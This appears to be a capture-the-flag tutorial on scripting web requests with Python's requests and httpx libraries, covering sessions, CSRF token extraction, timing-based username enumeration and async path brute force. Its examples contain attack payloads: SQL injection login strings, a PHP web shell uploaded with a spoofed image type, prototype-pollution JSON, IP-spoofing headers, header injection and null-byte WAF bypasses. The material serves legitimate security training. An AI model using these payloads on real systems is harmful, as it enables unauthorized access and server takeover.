## Automating HTTP Interactions with requests and httpx

### The Underlying Concept: HTTP as a Protocol

HTTP is a stateless, text-based application-layer protocol running over TCP (HTTP/1.1) or QUIC (HTTP/3). Every interaction is a **request–response pair**. At the wire level, an HTTP/1.1 request looks like:

```
GET /flag?token=abc HTTP/1.1\r\n
Host: challenge.ctf.example\r\n
Cookie: session=eyJhbGci...\r\n
\r\n
```

The blank line (`\r\n\r\n`) separates headers from body. Understanding this structure matters in CTF because many web challenges exploit malformed, duplicate, or injected headers — and your automation must be precise at this level.

```mermaid
sequenceDiagram
    participant C as Client (your script)
    participant S as CTF Web Server

    C->>S: TCP connect (port 80/443)
    C->>S: HTTP Request (method, path, headers, body)
    S->>C: HTTP Response (status, headers, body)
    Note over C,S: Connection may persist (Keep-Alive)\nor close after one exchange
```

---

### Why Not Just Use a Browser

CTF web challenges require:
- Maintaining session state across dozens of requests automatically
- Injecting arbitrary headers, cookies, or body content the browser would sanitize
- Sending **malformed** requests (duplicate headers, oversized values, unusual encodings)
- Scripting multi-step attack chains (login → CSRF token extraction → forged POST → flag retrieval)
- Timing attacks requiring precise measurement of response latency
- Parallelizing hundreds of requests for enumeration or brute force

---

### `requests`: The Standard Synchronous Client

#### Session Object — The Most Important Concept

The bare `requests.get()` function is stateless. For CTF, always use a **Session**:

```python
import requests

s = requests.Session()
```

A `Session` object automatically:
- Persists cookies across requests (critical for authenticated flows)
- Reuses the underlying TCP connection (Keep-Alive)
- Allows setting default headers, auth, and proxies once

**Key Points:**
- Every CTF web challenge that involves login requires a Session.
- Without a Session, cookies from `/login` are not sent to `/flag`.

---

#### Making Requests

```python
# GET with query parameters
r = s.get(
    'http://challenge.ctf.example/search',
    params={'q': "' OR 1=1 --", 'page': 2},
    # params encodes to: ?q=%27+OR+1%3D1+--&page=2
)

# POST with form data (application/x-www-form-urlencoded)
r = s.post(
    'http://challenge.ctf.example/login',
    data={'username': 'admin', 'password': "' OR '1'='1"},
    # Content-Type: application/x-www-form-urlencoded
)

# POST with JSON body (application/json)
r = s.post(
    'http://challenge.ctf.example/api/query',
    json={'user': 'admin', '__proto__': {'isAdmin': True}},
    # Content-Type: application/json; serialized automatically
)

# POST with file upload (multipart/form-data)
r = s.post(
    'http://challenge.ctf.example/upload',
    files={'file': ('shell.php', b'<?php system($_GET["cmd"]); ?>', 'image/jpeg')},
    # tuple: (filename, file_content, content_type)
)

# PUT, PATCH, DELETE
r = s.put('http://challenge.ctf.example/api/user/1', json={'role': 'admin'})
r = s.delete('http://challenge.ctf.example/api/user/2')
```

**Key Points:**
- `params=` appends to the URL query string, URL-encoding values automatically.
- `data=` sends form-encoded body.
- `json=` serializes a dict to JSON and sets `Content-Type: application/json`.
- `files=` constructs multipart body. The tuple `(filename, content, mimetype)` lets you spoof the filename and MIME type — critical for upload bypass challenges.

---

#### Reading Responses

```python
r = s.get('http://challenge.ctf.example/flag')

r.status_code           # int: 200, 302, 403, 500 ...
r.headers               # CaseInsensitiveDict of response headers
r.headers['Set-Cookie'] # specific header
r.cookies               # RequestsCookieJar
r.text                  # response body decoded as string (uses charset from headers)
r.content               # response body as raw bytes
r.json()                # parse body as JSON -> dict (raises if not valid JSON)
r.url                   # final URL after any redirects
r.history               # list of Response objects for each redirect hop
```

**Key Points:**
- Use `r.content` when dealing with binary responses (images, downloads, binary flags).
- Use `r.text` for HTML/JSON responses you will parse with regex or BeautifulSoup.
- `r.json()` is equivalent to `json.loads(r.text)` but raises `requests.JSONDecodeError` on failure.

---

#### Controlling Redirects

By default, `requests` follows redirects automatically. In CTF this can hide important intermediate responses:

```python
# Disable redirect following
r = s.get('http://challenge.ctf.example/admin', allow_redirects=False)

print(r.status_code)        # 302
print(r.headers['Location']) # where it redirects to
print(r.text)                # body of the 302 response (may contain flag!)
```

**Why this matters:** Some challenges put the flag in the body of the redirect response, or in a header. Automatic redirect following discards that data.

---

#### Custom Headers and Cookies

```python
# Set headers for all requests in session
s.headers.update({
    'User-Agent': 'Mozilla/5.0 (CTF Bot)',
    'X-Forwarded-For': '127.0.0.1',    # IP spoofing attempt
    'X-Real-IP': '127.0.0.1',
    'Referer': 'http://challenge.ctf.example/admin',
})

# Override per-request
r = s.get(url, headers={'Authorization': 'Bearer eyJhbGci...'})

# Set cookies manually
s.cookies.set('admin', 'true', domain='challenge.ctf.example')
s.cookies.set('session', 'forged_token')

# Or via header string
r = s.get(url, headers={'Cookie': 'session=abc; role=admin'})
```

---

#### Proxying Through Burp Suite

This is the single most useful pattern for CTF web debugging. Route your script's traffic through Burp to inspect and modify it:

```python
proxies = {
    'http': 'http://127.0.0.1:8080',
    'https': 'http://127.0.0.1:8080',
}

# verify=False disables SSL cert check (Burp uses a self-signed cert)
r = s.get('https://challenge.ctf.example/flag', proxies=proxies, verify=False)
```

Combine with `requests.packages.urllib3.disable_warnings()` to suppress SSL warnings in output.

---

### Extracting Data from Responses

#### Regex on HTML

```python
import re

html = r.text

# Extract flag pattern
flag = re.search(r'[A-Z0-9_]+\{[^}]+\}', html)
if flag:
    print(flag.group())

# Extract CSRF token from hidden input
csrf = re.search(r'<input[^>]+name=["\']csrf_token["\'][^>]+value=["\']([^"\']+)["\']', html)
token = csrf.group(1) if csrf else None

# Extract all hrefs
links = re.findall(r'href=["\']([^"\']+)["\']', html)
```

#### BeautifulSoup for Structured HTML

```python
from bs4 import BeautifulSoup

soup = BeautifulSoup(r.text, 'html.parser')

# Find hidden inputs (CSRF tokens, nonces)
hidden = soup.find('input', {'type': 'hidden', 'name': 'csrf_token'})
token = hidden['value'] if hidden else None

# Find all links
links = [a['href'] for a in soup.find_all('a', href=True)]

# Find flag in specific element
flag_div = soup.find('div', {'id': 'flag'})
print(flag_div.text if flag_div else "Not found")
```

---

### Worked Example: Full Login → CSRF → Admin Action Chain

**Challenge:** Login as a normal user, extract CSRF token, forge an admin action.

```python
import requests, re
from bs4 import BeautifulSoup

s = requests.Session()
BASE = 'http://challenge.ctf.example'

# Step 1: GET the login page to receive session cookie and CSRF token
r = s.get(f'{BASE}/login')
soup = BeautifulSoup(r.text, 'html.parser')
csrf = soup.find('input', {'name': 'csrf_token'})['value']
print(f"[*] CSRF token: {csrf}")

# Step 2: POST credentials + CSRF token
r = s.post(f'{BASE}/login', data={
    'username': 'user',
    'password': 'password123',
    'csrf_token': csrf,
})
# Session cookie is now stored in s.cookies automatically

# Step 3: Confirm login
r = s.get(f'{BASE}/profile')
print(f"[*] Profile status: {r.status_code}")

# Step 4: Attempt admin panel — extract new CSRF token for that form
r = s.get(f'{BASE}/admin/action')
csrf2 = re.search(r'name="csrf_token" value="([^"]+)"', r.text).group(1)

# Step 5: Forge admin action
r = s.post(f'{BASE}/admin/action', data={
    'action': 'get_flag',
    'csrf_token': csrf2,
})

flag = re.search(r'[A-Z0-9_]+\{[^}]+\}', r.text)
print(f"[+] Flag: {flag.group() if flag else 'not found'}")
print(r.text[:500])  # print partial response for debugging
```

---

### Worked Example: Timing Attack on Username Enumeration

**Challenge:** Login endpoint takes longer to respond for valid usernames (because it runs bcrypt comparison). Enumerate valid usernames by measuring response time.

```python
import requests, time

s = requests.Session()
BASE = 'http://challenge.ctf.example'

wordlist = open('/usr/share/seclists/Usernames/top-usernames-shortlist.txt').read().splitlines()

results = []
for username in wordlist:
    start = time.perf_counter()
    r = s.post(f'{BASE}/login', data={
        'username': username,
        'password': 'wrongpassword',
    })
    elapsed = time.perf_counter() - start
    results.append((elapsed, username))
    print(f"{elapsed:.3f}s  {username}")

results.sort(reverse=True)
print("\n[+] Likely valid usernames (slowest responses):")
for t, u in results[:5]:
    print(f"  {t:.3f}s  {u}")
```

[Inference] Timing attacks over a network have high variance due to latency jitter. This approach is more reliable on local network challenges or when the time difference is large (e.g., >100ms). Behavior depends on the server and network conditions and is not guaranteed to produce clean separation.

---

### `httpx`: Async and HTTP/2 Capable

`httpx` mirrors the `requests` API but adds:
- **Async support** via `AsyncClient` — run hundreds of requests concurrently with `asyncio`
- **HTTP/2** support (some CTF challenges specifically require it)
- Stricter defaults (redirects off by default in some versions)

#### Synchronous httpx (drop-in requests replacement)

```python
import httpx

with httpx.Client(follow_redirects=True) as client:
    r = client.get('http://challenge.ctf.example/flag')
    print(r.text)
```

#### Async httpx — Parallel Requests

```python
import httpx, asyncio

BASE = 'http://challenge.ctf.example'

async def fetch(client, path):
    r = await client.get(f'{BASE}{path}')
    return path, r.status_code, r.text[:100]

async def main():
    paths = [f'/file/{i}' for i in range(500)]  # enumerate 500 paths
    
    async with httpx.AsyncClient(follow_redirects=False, timeout=5.0) as client:
        tasks = [fetch(client, p) for p in paths]
        results = await asyncio.gather(*tasks, return_exceptions=True)
    
    for path, status, body in results:
        if isinstance(path, Exception):
            continue
        if status == 200:
            print(f"[+] {path} -> {status}: {body}")

asyncio.run(main())
```

**Key Points:**
- `asyncio.gather(*tasks)` runs all coroutines concurrently, bounded by the event loop and connection pool.
- `httpx.AsyncClient` has a default connection pool limit. For very high concurrency, set `limits=httpx.Limits(max_connections=200)`.
- `return_exceptions=True` prevents one failed request from cancelling all others.

**When to use httpx over requests:**
- You need to enumerate hundreds of paths quickly (directory brute force, IDOR enumeration)
- The challenge server speaks HTTP/2
- You need concurrent requests without threading complexity

---

### HTTP/2-Specific CTF Scenarios

Some challenges only work correctly over HTTP/2, or exploit differences between HTTP/1.1 and HTTP/2 parsing (HTTP Request Smuggling variants):

```python
import httpx

# HTTP/2 requires HTTPS in most implementations
with httpx.Client(http2=True, verify=False) as client:
    r = client.get('https://challenge.ctf.example/flag')
    print(r.http_version)   # "HTTP/2"
    print(r.text)
```

---

### Sending Raw / Malformed Requests

`requests` and `httpx` enforce HTTP correctness. For challenges requiring malformed requests (header injection, request smuggling, non-standard methods), drop to raw sockets or use `urllib3` directly:

```python
import socket

raw = (
    b"GET /flag HTTP/1.1\r\n"
    b"Host: challenge.ctf.example\r\n"
    b"X-Injected: value\r\nX-Second-Header: injected\r\n"  # header injection
    b"Content-Length: 0\r\n"
    b"\r\n"
)

with socket.socket() as s:
    s.connect(('challenge.ctf.example', 80))
    s.sendall(raw)
    print(s.recv(4096).decode())
```

For HTTP Request Smuggling (TE.CL, CL.TE), use the dedicated tool `smuggler` or craft payloads manually with raw sockets — `requests` will not send them.

---

### Rate Limiting and Retry Logic

```python
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

s = requests.Session()

retry = Retry(
    total=5,                        # retry up to 5 times
    backoff_factor=0.5,             # wait 0.5, 1.0, 2.0, 4.0, 8.0 seconds between retries
    status_forcelist=[429, 500, 502, 503],  # retry on these status codes
)

adapter = HTTPAdapter(max_retries=retry)
s.mount('http://', adapter)
s.mount('https://', adapter)
```

**Key Points:**
- `backoff_factor` computes sleep time as `backoff_factor * (2 ** (retry_number - 1))`.
- `status_forcelist` triggers retry on specific HTTP status codes, not just connection errors.
- Mount the adapter to both `http://` and `https://` prefixes.

---

### Handling Multipart, Encodings, and Content Types

```python
# Send raw body with custom Content-Type
r = s.post(url,
    data=b'\x00\x01\x02PAYLOAD',
    headers={'Content-Type': 'application/octet-stream'}
)

# URL-encoded body with non-standard encoding (bypass WAF)
r = s.post(url,
    data='username=admin%00&password=x',  # null byte injection
    headers={'Content-Type': 'application/x-www-form-urlencoded'}
)

# Send body that looks like JSON but has duplicate keys (parser confusion)
r = s.post(url,
    data='{"role":"user","role":"admin"}',
    headers={'Content-Type': 'application/json'}
)
```

[Inference] Parser confusion via duplicate JSON keys or null bytes is server-dependent. Behavior varies by framework and language. These are recognized CTF patterns but outcomes depend on the specific target implementation.

---

### Useful Patterns Reference

| Task | Pattern |
|---|---|
| Maintain session/cookies | `requests.Session()` |
| Follow redirects manually | `allow_redirects=False` then check `Location` header |
| Proxy through Burp | `proxies={'http': 'http://127.0.0.1:8080'}`, `verify=False` |
| Extract CSRF token | `BeautifulSoup` or `re.search` on response HTML |
| Upload file with spoofed name | `files={'file': ('evil.php', content, 'image/jpeg')}` |
| Parallel requests | `httpx.AsyncClient` + `asyncio.gather` |
| Timing attack | `time.perf_counter()` around `s.post()` |
| Send raw malformed HTTP | Raw `socket` module |
| Parse JSON response | `r.json()` |
| Download binary content | `r.content` (bytes) |
| Enumerate paths | Async httpx loop or `concurrent.futures.ThreadPoolExecutor` |

---

### Complete CTF Web Script Template

```python
#!/usr/bin/env python3
"""
CTF Web Automation Template
Usage: python3 solve.py
"""
import requests, re, sys
from bs4 import BeautifulSoup

# ── Config ───────────────────────────────────────────────────────
BASE = 'http://challenge.ctf.example'
PROXIES = {'http': 'http://127.0.0.1:8080'}  # comment out when not using Burp
FLAG_PATTERN = re.compile(r'[A-Z0-9_]+\{[^}]+\}')

# ── Session setup ────────────────────────────────────────────────
s = requests.Session()
s.headers.update({'User-Agent': 'Mozilla/5.0'})
# s.proxies = PROXIES
# s.verify = False

def get(path, **kwargs):
    r = s.get(f'{BASE}{path}', **kwargs)
    print(f'GET {path} -> {r.status_code}')
    return r

def post(path, **kwargs):
    r = s.post(f'{BASE}{path}', **kwargs)
    print(f'POST {path} -> {r.status_code}')
    return r

def extract_flag(text):
    m = FLAG_PATTERN.search(text)
    return m.group() if m else None

# ── Solve logic ──────────────────────────────────────────────────
def solve():
    # 1. Get login page
    r = get('/login')
    soup = BeautifulSoup(r.text, 'html.parser')
    
    csrf_input = soup.find('input', {'name': 'csrf_token'})
    csrf = csrf_input['value'] if csrf_input else ''
    
    # 2. Login
    r = post('/login', data={
        'username': 'admin',
        'password': "' OR '1'='1' -- ",
        'csrf_token': csrf,
    })
    
    flag = extract_flag(r.text)
    if flag:
        print(f'[+] Flag: {flag}')
        sys.exit(0)
    
    # 3. Access protected resource
    r = get('/flag', allow_redirects=False)
    flag = extract_flag(r.text) or extract_flag(r.headers.get('Location', ''))
    if flag:
        print(f'[+] Flag: {flag}')
        sys.exit(0)
    
    print('[-] Flag not found')
    print(r.text[:1000])

if __name__ == '__main__':
    solve()
```

---

**Related Topics**

- HTTP Request Smuggling — CL.TE and TE.CL attacks with raw sockets
- Cookie and JWT forgery — manipulating session tokens in automated scripts
- GraphQL enumeration and injection with `requests`
- WebSocket clients for CTF — `websockets` and `websocket-client` libraries
- Blind SQL injection automation — time-based and boolean-based scripted extraction
- SSRF exploitation chains with redirect following control
- Web cache poisoning — scripting header injection at scale
- OAuth and OIDC flow automation in CTF web challenges
- Fuzzing web parameters with `ffuf` versus Python scripting tradeoffs